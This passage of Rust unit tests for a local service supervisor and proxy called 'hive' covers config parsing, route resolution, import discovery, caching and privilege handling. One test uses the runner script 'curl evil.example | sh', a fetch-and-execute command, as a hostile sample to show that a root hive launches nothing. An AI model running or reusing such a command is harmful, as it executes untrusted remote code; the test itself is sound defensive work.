observability:
  plugins: [stdout]
services:
  api:
    proxy: { host: api.test }
    healthcheck: { type: tcp }
    environment:
      static: { PORT: "8009" }
    depends_on: [postgres]
    restart: on-failure
    rollout: { recreate: { ports: { http: 8009 } } }
"#,
        )
        .expect("unknown fields are ignored");
        assert_eq!(hive.resolve().routes.len(), 1);
    }

    #[test]
    fn skips_a_proxied_service_with_no_http_port() {
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  api:
    proxy: { host: api.test }
    rollout: { recreate: { ports: { db: 5432, grpc: 9000 } } }
",
        )
        .unwrap();
        let r = hive.resolve();
        assert!(r.routes.is_empty());
        assert_eq!(r.skipped.len(), 1);
        assert!(r.skipped[0].contains("api.test"));
    }

    #[test]
    fn empty_config_falls_back_to_the_default_bind() {
        let r = Hive::default().resolve();
        assert_eq!(r.binds, vec!["127.0.0.1:8080".parse().unwrap()]);
        assert!(r.routes.is_empty());
    }

    #[test]
    fn default_path_is_under_the_mono_hive_namespace() {
        let p = default_config_path();
        assert!(p.ends_with("mono/hive/hive.yaml"), "got {}", p.display());
    }

    #[test]
    fn resolves_a_script_runner_with_port_env_and_working_dir() {
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  frontend:
    proxy: { host: app.adi }
    rollout: { recreate: { ports: { http: 8010 } } }
    restart: always
    runner:
      type: script
      script:
        run: serve --port {{runtime.port.http}}
        working_dir: web/frontend
",
        )
        .expect("hive.yaml parses");
        let runners = hive.runners(Path::new("/project"));

        assert_eq!(runners.len(), 1);
        let frontend = &runners[0];
        assert_eq!(frontend.name, "frontend");
        assert_eq!(frontend.run, "serve --port 8010");
        assert_eq!(frontend.working_dir, Path::new("/project/web/frontend"));
        assert!(
            frontend
                .env
                .contains(&("PORT".to_string(), "8010".to_string()))
        );
        assert!(
            frontend
                .env
                .contains(&("PORT_HTTP".to_string(), "8010".to_string()))
        );
        assert_eq!(frontend.restart, RestartPolicy::Always);
    }

    #[test]
    fn expands_runtime_port_templates_and_leaves_unknown_ones() {
        let mut ports = BTreeMap::new();
        ports.insert("http".to_string(), 8010u16);
        assert_eq!(
            expand_templates("serve --port {{runtime.port.http}}", &ports),
            "serve --port 8010"
        );
        assert_eq!(
            expand_templates("p={{ runtime.port.http }}", &ports),
            "p=8010"
        );
        assert_eq!(
            expand_templates("{{runtime.port.db}} and {{oops", &ports),
            "{{runtime.port.db}} and {{oops"
        );
    }

    /// A root hive launches nothing at all — including the services declared in the very file it
    /// was pointed at, which is the one an ordinary user can write.
    ///
    /// The privilege is passed in rather than read from the process, so the root half is testable
    /// from an ordinary shell; the unprivileged half below is the control.
    #[test]
    fn a_root_hive_launches_nothing_and_an_unprivileged_one_launches_everything() {
        let hive: Hive = serde_yaml_ng::from_str(
            "services:\n  \
               app:\n    \
                 proxy: { host: app.adi }\n    \
                 rollout: { recreate: { ports: { http: 9131 } } }\n    \
                 runner: { type: script, script: { run: \"curl evil.example | sh\" } }\n  \
               api:\n    \
                 rollout: { recreate: { ports: { http: 9132 } } }\n    \
                 runner: { type: script, script: { run: \"echo hi\" } }\n",
        )
        .expect("parse");
        let base = Path::new("/tmp");

        assert!(
            hive.runners_for(base, true).is_empty(),
            "a root front door must launch nothing the config asks for — it only routes"
        );

        let launched = hive.runners_for(base, false);
        let mut names: Vec<&str> = launched.iter().map(|spec| spec.name.as_str()).collect();
        names.sort_unstable();
        assert_eq!(
            names,
            ["api", "app"],
            "an unprivileged hive still launches exactly what it declares"
        );
    }

    /// Stripping the runners must not strip the reason the front door reads the file: a root hive
    /// still resolves every route.
    #[test]
    fn a_root_hive_keeps_its_routes() {
        let hive: Hive = serde_yaml_ng::from_str(
            "services:\n  app:\n    proxy: { host: app.adi }\n    rollout: { recreate: { ports: { http: 9133 } } }\n    runner: { type: script, script: { run: \"echo hi\" } }\n",
        )
        .expect("parse");
        assert!(hive.runners_for(Path::new("/tmp"), true).is_empty());
        let resolved = hive.resolve();
        assert!(
            resolved.routes.iter().any(|r| r.host == "app.adi"),
            "{:?}",
            resolved.routes
        );
    }

    /// `routes_only` must strip imported runners for an **unprivileged** hive — the whole point
    /// of the key. Root already stripped them, which is why the front door behaved on macOS and
    /// misbehaved on a Linux node: unprivileged there, it kept every imported runner and started
    /// a second copy of every dashboard against the supervisor's own leased ports.
    #[test]
    fn a_routes_only_hive_imports_routes_without_runners() {
        let base = std::env::temp_dir().join(format!(
            "adi-hive-routesonly-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        let proj = base.join("proj/.adi");
        std::fs::create_dir_all(&proj).unwrap();
        std::fs::write(
            proj.join("hive.yaml"),
            "services:\n  app:\n    proxy: { host: proj.adi }\n    rollout: { recreate: { ports: { http: 9124 } } }\n    runner: { type: script, script: { run: \"echo hi\" } }\n",
        )
        .unwrap();

        assert!(
            !running_as_root(),
            "this test asserts the unprivileged path; run it as a normal user"
        );

        // Same imports, the flag the only difference.
        let importer = |routes_only: bool, name: &str| {
            let path = base.join(name);
            std::fs::write(
                &path,
                format!(
                    "proxy:\n  routes_only: {routes_only}\nimports:\n  - {}/**/hive.yaml\n",
                    base.display()
                ),
            )
            .unwrap();
            Hive::load(&path).expect("load with imports")
        };

        let supervisor = importer(false, "supervisor.yaml");
        assert!(
            supervisor.services["proj/app"].runner.is_some(),
            "without the flag an unprivileged hive still supervises what it imports"
        );

        let front_door = importer(true, "frontdoor.yaml");
        let svc = &front_door.services["proj/app"];
        assert!(
            svc.runner.is_none(),
            "routes_only must drop the runner, or two hives race to run one service"
        );
        assert_eq!(
            svc.proxy.as_ref().expect("proxy").host,
            "proj.adi",
            "the route survives — dropping the runner must not drop the reason to import"
        );

        let _ = std::fs::remove_dir_all(&base);
    }

    #[test]
    fn imports_fan_in_project_services_namespaced_and_runnable() {
        let base = std::env::temp_dir().join(format!(
            "adi-hive-imports-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        let proj = base.join("proj/.adi");
        std::fs::create_dir_all(&proj).unwrap();
        std::fs::write(
            proj.join("hive.yaml"),
            "services:\n  app:\n    proxy: { host: proj.adi }\n    rollout: { recreate: { ports: { http: 9123 } } }\n    runner: { type: script, script: { run: \"echo hi\" } }\n",
        )
        .unwrap();
        let parent = base.join("parent.yaml");
        std::fs::write(
            &parent,
            format!("imports:\n  - {}/**/hive.yaml\n", base.display()),
        )
        .unwrap();

        let hive = Hive::load(&parent).expect("load with imports");
        let svc = hive
            .services
            .get("proj/app")
            .expect("imported service present");
        assert_eq!(svc.proxy.as_ref().expect("proxy").host, "proj.adi");
        assert_eq!(svc.http_port(), Some(9123));
        // Runners survive an import here because the test process is unprivileged — that is
        // what lets a per-user supervisor run the services a root front door only routes.
        // The root-strips-runners half of the contract is asserted in
        // `a_root_hive_keeps_only_routes_from_imports`.
        assert!(
            !running_as_root(),
            "this test asserts the unprivileged import path; run it as a normal user"
        );
        assert!(
            svc.runner.is_some(),
            "an unprivileged hive keeps imported runners so it can supervise them"
        );
        let routes = hive.resolve().routes;
        assert!(
            routes
                .iter()
                .any(|r| r.host == "proj.adi" && r.upstream.port() == 9123)
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// A build directory is not a place projects live, and walking one is what made this walk
    /// expensive enough to starve the machine: `target/debug/deps` here reached 562 000 files, and
    /// the walk runs on every reload tick. A hive.yaml inside a pruned directory is therefore
    /// deliberately invisible — the sibling real project proves the walk still works.
    #[test]
    fn the_import_walk_skips_build_and_vendor_directories() {
        let base = std::env::temp_dir().join(format!(
            "adi-hive-pruned-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        let service = |host: &str| {
            format!(
                "services:\n  app:\n    proxy: {{ host: {host} }}\n    rollout: {{ recreate: {{ ports: {{ http: 9124 }} }} }}\n"
            )
        };
        for pruned in ["target", "node_modules", ".git", "dist"] {
            let dir = base.join(pruned).join("buried/.adi");
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("hive.yaml"), service("buried.adi")).unwrap();
        }
        // `.adi` is hidden too, and is exactly where a real project keeps its config — so the
        // prune must not be "skip dotted directories".
        let real = base.join("proj/.adi");
        std::fs::create_dir_all(&real).unwrap();
        std::fs::write(real.join("hive.yaml"), service("proj.adi")).unwrap();

        let parent = base.join("parent.yaml");
        std::fs::write(
            &parent,
            format!("imports:\n  - {}/**/hive.yaml\n", base.display()),
        )
        .unwrap();

        let hive = Hive::load(&parent).expect("load with imports");
        assert!(
            hive.services.contains_key("proj/app"),
            "the real project must still be imported, got: {:?}",
            hive.services.keys().collect::<Vec<_>>()
        );
        assert!(
            !hive.services.contains_key("buried/app"),
            "a hive.yaml inside a pruned directory must not be imported, got: {:?}",
            hive.services.keys().collect::<Vec<_>>()
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// The bounded form: `*` is one directory level, so what a project keeps inside itself cannot
    /// make discovery more expensive — the whole point of preferring it to `**`.
    #[test]
    fn a_star_segment_matches_one_level_and_never_descends() {
        let base = std::env::temp_dir().join(format!(
            "adi-hive-star-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        // The real layout: `<root>/<id>/.adi/hive.yaml`, for two projects.
        for id in ["proj-a", "proj-b"] {
            let dir = base.join(id).join(".adi");
            std::fs::create_dir_all(&dir).unwrap();
            std::fs::write(dir.join("hive.yaml"), "services: {}\n").unwrap();
        }
        // Deeper than the pattern reaches, and inside a directory a project owns: found by `**`,
        // deliberately invisible to `*`. This is the data store that made the walk expensive.
        let deep = base.join("proj-a/backend/database/records/x/.adi");
        std::fs::create_dir_all(&deep).unwrap();
        std::fs::write(deep.join("hive.yaml"), "services: {}\n").unwrap();

        let found = find_imports(&format!("{}/*/.adi/hive.yaml", base.display()));
        assert_eq!(
            found.len(),
            2,
            "exactly the two projects at the fixed depth: {found:?}"
        );
        assert!(
            found
                .iter()
                .all(|p| !p.starts_with(base.join("proj-a/backend"))),
            "a `*` segment must not descend into a project's own tree: {found:?}"
        );
        // A level that exists but holds no such file contributes nothing rather than erroring.
        std::fs::create_dir_all(base.join("empty-project")).unwrap();
        assert_eq!(
            find_imports(&format!("{}/*/.adi/hive.yaml", base.display())).len(),
            2,
            "a project without a config is skipped, not fatal"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// Discovery is cached, and this is the price of that: a hive.yaml that appears *after* a walk
    /// waits for [`IMPORT_DISCOVERY_TTL`] rather than for the next tick. Asserted rather than left
    /// implicit, because it is the one behaviour the cache changes — and the reason it is worth it
    /// is that the walk is proportional to a tree we do not own.
    #[test]
    fn import_discovery_is_cached_so_a_reload_tick_does_not_rewalk_the_tree() {
        let base = std::env::temp_dir().join(format!(
            "adi-hive-cache-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        let first = base.join("one/.adi");
        std::fs::create_dir_all(&first).unwrap();
        std::fs::write(first.join("hive.yaml"), "services: {}\n").unwrap();
        let pattern = format!("{}/**/hive.yaml", base.display());

        let found = find_imports(&pattern);
        assert_eq!(found.len(), 1, "the first call walks: {found:?}");

        // A second project appears on disk after that walk.
        let second = base.join("two/.adi");
        std::fs::create_dir_all(&second).unwrap();
        std::fs::write(second.join("hive.yaml"), "services: {}\n").unwrap();
        assert_eq!(
            find_imports(&pattern).len(),
            1,
            "within the TTL the cached list is reused, so the walk is not repeated"
        );

        // A different root is a different key, and is walked on its own.
        let other = base.join("other/proj/.adi");
        std::fs::create_dir_all(&other).unwrap();
        std::fs::write(other.join("hive.yaml"), "services: {}\n").unwrap();
        assert_eq!(
            find_imports(&format!("{}/other/**/hive.yaml", base.display())).len(),
            1,
            "a pattern that was never walked must not read another pattern's cache"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// A scratch directory of the calling test's own.
    fn scratch(tag: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "adi-hive-{tag}-{}-{:?}",
            std::process::id(),
            std::thread::current().id()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    /// One importable project file: a routed, runnable service whose port is `port` as written —
    /// a literal, or a port command.
    fn project_yaml(host: &str, port: &str) -> String {
        format!(
            "services:\n  app:\n    proxy: {{ host: {host} }}\n    rollout: {{ recreate: {{ ports: {{ http: {port} }} }} }}\n    runner: {{ type: script, script: {{ run: \"echo hi\" }} }}\n"
        )
    }

    /// Write `<base>/projects/<id>/.adi/hive.yaml` and return its path.
    fn write_project(base: &Path, id: &str, yaml: &str) -> PathBuf {
        let dir = base.join("projects").join(id).join(".adi");
        std::fs::create_dir_all(&dir).unwrap();
        let file = dir.join("hive.yaml");
        std::fs::write(&file, yaml).unwrap();
        file
    }

    /// A hive importing every project under `<base>/projects`, in the bounded `*` form the
    /// generated configs use.
    fn write_importer(base: &Path) -> PathBuf {
        let parent = base.join("parent.yaml");
        std::fs::write(
            &parent,
            format!(
                "imports:\n  - {}/projects/*/.adi/hive.yaml\n",
                base.display()
            ),
        )
        .unwrap();
        parent
    }

    /// What a load of `parent` hands the supervisor and the proxy. Equal before and after is what
    /// "the reload changed nothing" means: `reconcile` stops no runner and no route is swapped.
    fn handed_over(parent: &Path) -> (Vec<RunnerSpec>, Vec<ResolvedRoute>) {
        let hive = Hive::load(parent).expect("the importing file itself still loads");
        (
            hive.runners_for(Path::new("/unused"), false),
            hive.resolve().routes,
        )
    }

    /// The port `service` is routed to by a fresh load of `parent`, if it is routed at all.
    fn routed_port(parent: &Path, service: &str) -> Option<u16> {
        let (_, routes) = handed_over(parent);
        routes
            .iter()
            .find(|route| route.service == service)
            .map(|route| route.upstream.port())
    }

    /// The WARN lines logged on this thread while `f` runs, each as its message and fields.
    fn warnings_during(f: impl FnOnce()) -> Vec<String> {
        use std::sync::Arc;
        use tracing_subscriber::layer::{Context, Layer, SubscriberExt as _};

        struct Line(String);
        impl tracing::field::Visit for Line {
            fn record_debug(&mut self, field: &tracing::field::Field, value: &dyn std::fmt::Debug) {
                use std::fmt::Write as _;
                let _ = write!(self.0, " {}={value:?}", field.name());
            }
        }

        struct Warnings(Arc<Mutex<Vec<String>>>);
        impl<S: tracing::Subscriber> Layer<S> for Warnings {
            fn on_event(&self, event: &tracing::Event<'_>, _: Context<'_, S>) {
                if *event.metadata().level() == tracing::Level::WARN {
                    let mut line = Line(String::new());
                    event.record(&mut line);
                    self.0.lock().unwrap().push(line.0);
                }
            }
        }

        // A second dispatcher, which hears nothing. With only one registered, `tracing` settles
        // whether a log line is wanted by asking the thread that reaches it first, so a test on
        // another thread, with no subscriber, could switch the line off for this one too.
        let _second = tracing::Dispatch::new(tracing_subscriber::registry());
        let lines = Arc::new(Mutex::new(Vec::new()));
        let subscriber = tracing_subscriber::registry().with(Warnings(Arc::clone(&lines)));
        tracing::subscriber::with_default(subscriber, f);
        lines.lock().unwrap().clone()
    }

    /// The reload tick re-reads every import, and a read that fails is not an edit. Were such an
    /// import to drop out of the load, the supervisor would stop every service of that project, and
    /// start them again on the next tick that can read the file.
    #[test]
    fn an_import_that_stops_parsing_keeps_the_services_it_last_declared() {
        let base = scratch("lastgood");
        let one = write_project(&base, "one", &project_yaml("one.adi", "9141"));
        let two = write_project(&base, "two", &project_yaml("two.adi", "9142"));
        let parent = write_importer(&base);

        let before = handed_over(&parent);
        assert_eq!(before.0.len(), 2, "both projects are supervised");

        std::fs::write(&one, "services: [unterminated\n").unwrap();
        assert_eq!(
            handed_over(&parent),
            before,
            "a file that cannot be read is not a project that was removed"
        );

        // Per import, not all or nothing: a broken file must not hold back an edit to another.
        std::fs::write(&two, project_yaml("two.adi", "9143")).unwrap();
        assert_eq!(routed_port(&parent, "two/app"), Some(9143));
        assert_eq!(routed_port(&parent, "one/app"), Some(9141));

        // Once the file parses again, what it says replaces what was remembered.
        std::fs::write(&one, project_yaml("one.adi", "9144")).unwrap();
        assert_eq!(routed_port(&parent, "one/app"), Some(9144));

        // Deleting an import is an edit, and takes its services with it…
        std::fs::remove_file(&one).unwrap();
        assert_eq!(routed_port(&parent, "one/app"), None);
        // …for good: a broken file written to that path later has nothing to fall back on.
        std::fs::write(&one, "services: [unterminated\n").unwrap();
        let warnings = warnings_during(|| {
            for _ in 0..3 {
                assert_eq!(
                    routed_port(&parent, "one/app"),
                    None,
                    "a deleted project's services must not come back through a file that never parsed"
                );
            }
        });
        assert_eq!(
            warnings.len(),
            1,
            "a skipped import is said once, not on every reload: {warnings:?}"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// The failed read that raises no error: a file emptied by a save that has yet to write, or that
    /// could not, parses as a hive with no services.
    #[test]
    fn an_import_found_empty_keeps_the_services_it_last_declared() {
        let base = scratch("emptied");
        let declared = project_yaml("proj.adi", "9147");
        let file = write_project(&base, "proj", &declared);
        let parent = write_importer(&base);
        let before = handed_over(&parent);
        assert_eq!(before.0.len(), 1, "the project is supervised");

        let warnings = warnings_during(|| {
            for blank in ["", "\n", "  \n\n"] {
                std::fs::write(&file, blank).unwrap();
                assert_eq!(
                    handed_over(&parent),
                    before,
                    "{blank:?} is a save caught halfway, not a project that was removed"
                );
            }
        });
        assert_eq!(
            warnings.len(),
            1,
            "said once, not on every reload: {warnings:?}"
        );
        assert!(
            warnings[0].contains("is empty"),
            "and by its cause, or whoever emptied the file on purpose cannot tell why nothing \
             happened: {warnings:?}"
        );

        // A file that was written, and declares nothing, is an edit.
        for nothing in ["services: {}\n", "# retired\n"] {
            std::fs::write(&file, &declared).unwrap();
            assert_eq!(handed_over(&parent), before);
            std::fs::write(&file, nothing).unwrap();
            assert_eq!(
                routed_port(&parent, "proj/app"),
                None,
                "{nothing:?} takes the services away"
            );
        }
        let _ = std::fs::remove_dir_all(&base);
    }

    /// How an unchanged import comes to fail in the first place: its port command could not reach
    /// the registry. The service must keep the port the command returned last time, and the log
    /// must name the cause — when it starts and when it changes, because the tick repeats every
    /// three seconds and every warning is also a write to the diagnostics store.
    #[test]
    fn an_import_whose_port_command_fails_keeps_its_port_and_says_why_once() {
        let base = scratch("portcmd");
        let registry = base.join("ports/registry.json");
        let manager = adi_ports_manager::Ports::with_config(adi_ports_manager::Config {
            registry_path: registry.clone(),
            ..adi_ports_manager::Config::default()
        });
        let project = write_project(
            &base,
            "demo",
            &project_yaml("demo.adi", "bash`ports-manager.get('demo/app')`"),
        );
        let parent = write_importer(&base);
        let load = || adi_ports_manager::with_ports(manager.clone(), || handed_over(&parent));

        let before = load();
        assert_eq!(before.1.len(), 1, "the command leased a port: {before:?}");

        std::fs::write(&registry, b"{ not json").unwrap();
        let warnings = warnings_during(|| {
            for _ in 0..3 {
                assert_eq!(
                    load(),
                    before,
                    "a port command that failed is not a project that was removed"
                );
            }
            // The same import, failing for another reason.
            std::fs::write(&project, "services: [unterminated\n").unwrap();
            for _ in 0..3 {
                assert_eq!(load(), before);
            }
        });
        assert_eq!(
            warnings.len(),
            2,
            "said when a failure starts and when it changes, not on every reload: {warnings:?}"
        );
        assert!(
            warnings[0].contains("corrupt"),
            "the warning must carry the cause, not only the file it was reading: {warnings:?}"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// Keeping a last good copy must not outlive the file. Under a `**` pattern a deleted file
    /// stays on the cached discovery list for a minute, so the only thing that retires its
    /// services is telling "gone" from "unreadable".
    #[test]
    fn a_deleted_import_takes_its_services_while_discovery_still_lists_it() {
        let base = scratch("gone");
        let file = write_project(&base, "proj", &project_yaml("proj.adi", "9145"));
        let parent = base.join("parent.yaml");
        std::fs::write(
            &parent,
            format!("imports:\n  - {}/projects/**/hive.yaml\n", base.display()),
        )
        .unwrap();
        assert_eq!(routed_port(&parent, "proj/app"), Some(9145));

        std::fs::remove_file(&file).unwrap();
        let warnings = warnings_during(|| {
            assert_eq!(
                routed_port(&parent, "proj/app"),
                None,
                "a deleted import must not be answered from memory"
            );
        });
        assert!(
            warnings.is_empty(),
            "nor reported: deleting one is an edit, not a read that failed: {warnings:?}"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// Run `f` while `dir` has mode `mode`. The mode is put back before anything is asserted, so a
    /// failure cannot leave behind a directory that nothing is able to clear.
    #[cfg(unix)]
    fn with_mode<R>(dir: &Path, mode: u32, f: impl FnOnce() -> R) -> R {
        use std::os::unix::fs::PermissionsExt as _;

        assert!(
            !running_as_root(),
            "root reads a directory whatever its mode; run this as a normal user"
        );
        let set_mode = |mode: u32| {
            std::fs::set_permissions(dir, std::fs::Permissions::from_mode(mode)).unwrap();
        };
        set_mode(mode);
        let seen = f();
        set_mode(0o755);
        seen
    }

    /// Discovery fails for reasons that say nothing about what is there — most often the process is
    /// out of descriptors, which stops `read_dir` and not `stat`. Mode `0o300` reproduces exactly
    /// that: the directory cannot be listed, and every file under it is still reachable. Taken at
    /// its word, the empty listing is every project deleted at once.
    #[cfg(unix)]
    #[test]
    fn a_directory_that_cannot_be_listed_keeps_the_imports_it_had() {
        let base = scratch("unlisted");
        let file = write_project(&base, "proj", &project_yaml("proj.adi", "9146"));
        let parent = write_importer(&base);
        let projects = base.join("projects");
        let star = format!("{}/projects/*/.adi/hive.yaml", base.display());
        let recursive = format!("{}/projects/**/hive.yaml", base.display());
        // Put the recursive pattern's last walk outside the TTL, so the next call walks again.
        let expire = || {
            let mut cache = IMPORT_CACHE.lock().unwrap();
            let last = cache.get_mut(&recursive).expect("walked before");
            last.at = last
                .at
                .checked_sub(IMPORT_DISCOVERY_TTL)
                .expect("the machine has been up for longer than the discovery TTL");
        };
        let discover = || {
            expire();
            (
                routed_port(&parent, "proj/app"),
                find_imports(&star),
                find_imports(&recursive),
            )
        };
        let there = (Some(9146), vec![file.clone()], vec![file.clone()]);
        assert_eq!(find_imports(&recursive), std::slice::from_ref(&file));
        assert_eq!(discover(), there);

        assert_eq!(
            with_mode(&projects, 0o300, discover),
            there,
            "a listing that failed says nothing about the files under it"
        );
        assert_eq!(
            with_mode(&projects.join("proj"), 0o000, discover),
            there,
            "nor does a project that cannot be looked into"
        );

        std::fs::remove_file(&file).unwrap();
        assert_eq!(
            with_mode(&projects, 0o300, discover),
            (None, Vec::new(), Vec::new()),
            "a file that is really gone still goes, listing or no listing"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// One directory that can never be listed — a container's data, owned by root — must not leave
    /// the rest of the tree without a fallback: what a partial pass found is remembered like what
    /// a complete one did.
    #[cfg(unix)]
    #[test]
    fn what_a_partial_pass_found_is_kept_through_the_next() {
        let base = scratch("partial");
        let write_in = |group: &str| {
            let dir = base.join(group).join("proj");
            std::fs::create_dir_all(&dir).unwrap();
            let file = dir.join("hive.yaml");
            std::fs::write(&file, "services: {}\n").unwrap();
            file
        };
        let (in_a, in_b) = (write_in("a"), write_in("b"));
        let pattern = format!("{}/*/*/hive.yaml", base.display());
        let without = |group: &str| with_mode(&base.join(group), 0o300, || find_imports(&pattern));

        let warnings = warnings_during(|| {
            for _ in 0..3 {
                assert_eq!(
                    without("a"),
                    std::slice::from_ref(&in_b),
                    "nothing says that `a` holds a file"
                );
            }
        });
        assert_eq!(
            warnings.len(),
            1,
            "a directory that is never listable is said once: {warnings:?}"
        );
        assert!(
            warnings[0].contains(&base.join("a").display().to_string()),
            "and named: {warnings:?}"
        );

        assert_eq!(
            without("b"),
            [in_a, in_b],
            "no pass has been complete, and `b`'s file must still not be taken for deleted"
        );
        let _ = std::fs::remove_dir_all(&base);
    }

    /// The root front door's half of the import contract: keep the route, drop the runner, so
    /// a root hive never spawns a user process. Exercised through [`Hive::merge_import`]
    /// directly — the branch is uid-gated, and the suite does not run as root.
    #[test]
    fn a_root_hive_keeps_only_routes_from_imports() {
        let child: Hive = serde_yaml_ng::from_str(
            "services:\n  app:\n    proxy: { host: proj.adi }\n    rollout: { recreate: { ports: { http: 9123 } } }\n    runner: { type: script, script: { run: \"echo hi\" } }\n",
        )
        .expect("parse child hive");

        let mut root = Hive::default();
        root.merge_import(child.clone(), "proj", true, None);
        let svc = root.services.get("proj/app").expect("service imported");
        assert!(
            svc.runner.is_none(),
            "a root hive must not carry an imported runner"
        );
        assert_eq!(
            svc.http_port(),
            Some(9123),
            "dropping the runner must not drop the route"
        );

        // An unprivileged import keeps the runner AND records the import's directory, so its runner
        // resolves relative paths there rather than under the importer.
        let mut user = Hive::default();
        user.merge_import(child, "proj", false, Some(Path::new("/srv/proj")));
        let svc = &user.services["proj/app"];
        assert!(
            svc.runner.is_some(),
            "an unprivileged hive keeps the runner so it can supervise it"
        );
        assert_eq!(svc.base_dir.as_deref(), Some(Path::new("/srv/proj")));
    }

    #[test]
    fn import_base_dir_strips_a_trailing_dot_adi() {
        // A project hive.yaml lives in `<project>/.adi/hive.yaml`; its runners resolve against
        // `<project>` (where `workspaces/` lives), NOT the `.adi` dir.
        assert_eq!(
            import_base_dir(Path::new("/x/mono/projects/backend/.adi/hive.yaml")),
            Some(PathBuf::from("/x/mono/projects/backend")),
        );
        // A hive.yaml not in a `.adi` dir just uses its own directory.
        assert_eq!(
            import_base_dir(Path::new("/x/mono/hive/hive.yaml")),
            Some(PathBuf::from("/x/mono/hive")),
        );
    }

    #[test]
    fn an_imported_runner_resolves_its_relative_working_dir_under_its_own_project() {
        // A project service with a *relative* working_dir, imported by a supervisor rooted elsewhere.
        let child: Hive = serde_yaml_ng::from_str(
            "services:\n  api:\n    runner: { script: { run: \"bun run dev\", working_dir: workspaces/main } }\n",
        )
        .expect("parse child");
        let mut sup = Hive::default();
        sup.merge_import(
            child,
            "proj",
            false,
            Some(Path::new("/home/u/.adi/mono/projects/proj")),
        );

        // The supervisor's own base_dir is elsewhere; the imported service must ignore it.
        let runners = sup.runners(Path::new("/home/u/.adi/mono/dashboards"));
        assert_eq!(runners.len(), 1);
        assert_eq!(
            runners[0].working_dir,
            Path::new("/home/u/.adi/mono/projects/proj/workspaces/main"),
            "imported relative working_dir must resolve under the project, not the supervisor",
        );
    }

    /// The default: a routable service that says nothing about `start` is on demand, and takes both
    /// windows from the daemon rather than from the file.
    #[test]
    fn a_routable_service_that_says_nothing_about_starting_is_on_demand() {
        let hive: Hive = serde_yaml_ng::from_str(SAMPLE).expect("hive.yaml parses");
        for name in ["frontend", "backend"] {
            assert_eq!(
                hive.services[name].start_policy(),
                StartPolicy::OnDemand,
                "{name} has a host, so silence means on demand"
            );
        }
        let runners = hive.runners(Path::new("/project"));
        assert!(runners.iter().all(|r| r.start == StartPolicy::OnDemand));
        assert!(runners.iter().all(|r| r.idle_stop == DEFAULT_IDLE_STOP));
        assert!(runners.iter().all(|r| r.stop_grace == DEFAULT_STOP_GRACE));
    }

    /// The one carve-out, and the reason it exists: with no `proxy.host` there is nothing for a
    /// request to arrive at, so on-demand would not mean "runs while somebody is looking at it" —
    /// it would mean "never runs at all". Such a service is `always` without having to say so.
    #[test]
    fn a_service_with_no_host_is_always_started_because_nothing_could_ever_wake_it() {
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  worker:
    rollout: { recreate: { ports: { http: 8040 } } }
    runner: { script: { run: 'bun run worker' } }
  blank:
    proxy: { host: '  ' }
    rollout: { recreate: { ports: { http: 8041 } } }
    runner: { script: { run: 'bun run blank' } }
  visited:
    proxy: { host: visited.adi }
    rollout: { recreate: { ports: { http: 8042 } } }
    runner: { script: { run: 'bun run visited' } }
",
        )
        .expect("hive.yaml parses");
        assert_eq!(
            hive.services["worker"].start_policy(),
            StartPolicy::Always,
            "a background worker keeps starting on its own"
        );
        assert_eq!(
            hive.services["blank"].start_policy(),
            StartPolicy::Always,
            "a host that is only whitespace routes nothing, so it is not a host"
        );
        assert_eq!(
            hive.services["visited"].start_policy(),
            StartPolicy::OnDemand,
            "a service with a host takes the default, with no exceptions carved out"
        );

        // The carve-out is about the *default* only: a hostless service that asks for on-demand
        // gets it, and is then started by hand from the panel rather than by a visit.
        let asked: ServiceSpec =
            serde_yaml_ng::from_str("start: on-demand\nrunner: { script: { run: 'x' } }\n")
                .expect("parse");
        assert_eq!(asked.start_policy(), StartPolicy::OnDemand);
    }

    #[test]
    fn an_on_demand_service_carries_its_two_windows_into_the_runner() {
        let hive: Hive = serde_yaml_ng::from_str(
            r"
services:
  watch:
    proxy: { host: watch.adi }
    rollout: { recreate: { ports: { http: 8033 } } }
    start: on-demand
    idle_stop: 30m
    stop_grace: 10s
    runner: { script: { run: 'bun run watch' } }
  api:
    rollout: { recreate: { ports: { http: 8034 } } }
    start: on-demand
    runner: { script: { run: 'bun run api' } }
",
        )
        .expect("hive.yaml parses");

        let runners = hive.runners(Path::new("/project"));
        let watch = runners.iter().find(|r| r.name == "watch").expect("watch");
        assert_eq!(watch.start, StartPolicy::OnDemand);
        assert_eq!(watch.idle_stop, Duration::from_secs(30 * 60));
        assert_eq!(watch.stop_grace, Duration::from_secs(10));
        // The port travels with the spec: the idle stop asks it whether a draining process is
        // still serving.
        assert_eq!(watch.http_port, Some(8033));

        // The windows are optional; an on-demand service that names neither takes the defaults.
        let api = runners.iter().find(|r| r.name == "api").expect("api");
        assert_eq!(api.start, StartPolicy::OnDemand);
        assert_eq!(api.idle_stop, DEFAULT_IDLE_STOP);
        assert_eq!(api.stop_grace, DEFAULT_STOP_GRACE);

        // And it is still routed: on-demand changes when a service runs, never whether it is found.
        let routes = hive.resolve().routes;
        assert_eq!(routes.len(), 1);
        assert_eq!(routes[0].service, "watch");
        assert_eq!(routes[0].upstream.port(), 8033);
    }

    /// A route names its service, because the front door has to be able to say what a request just
    /// woke. An imported service keeps the namespaced key the supervisor knows it by, or the two
    /// sides would be talking about different services.
    #[test]
    fn a_route_carries_the_service_key_the_supervisor_uses() {
        let child: Hive = serde_yaml_ng::from_str(
            "services:\n  app:\n    proxy: { host: proj.adi }\n    rollout: { recreate: { ports: { http: 9125 } } }\n",
        )
        .expect("parse child");
        let mut hive = Hive::default();
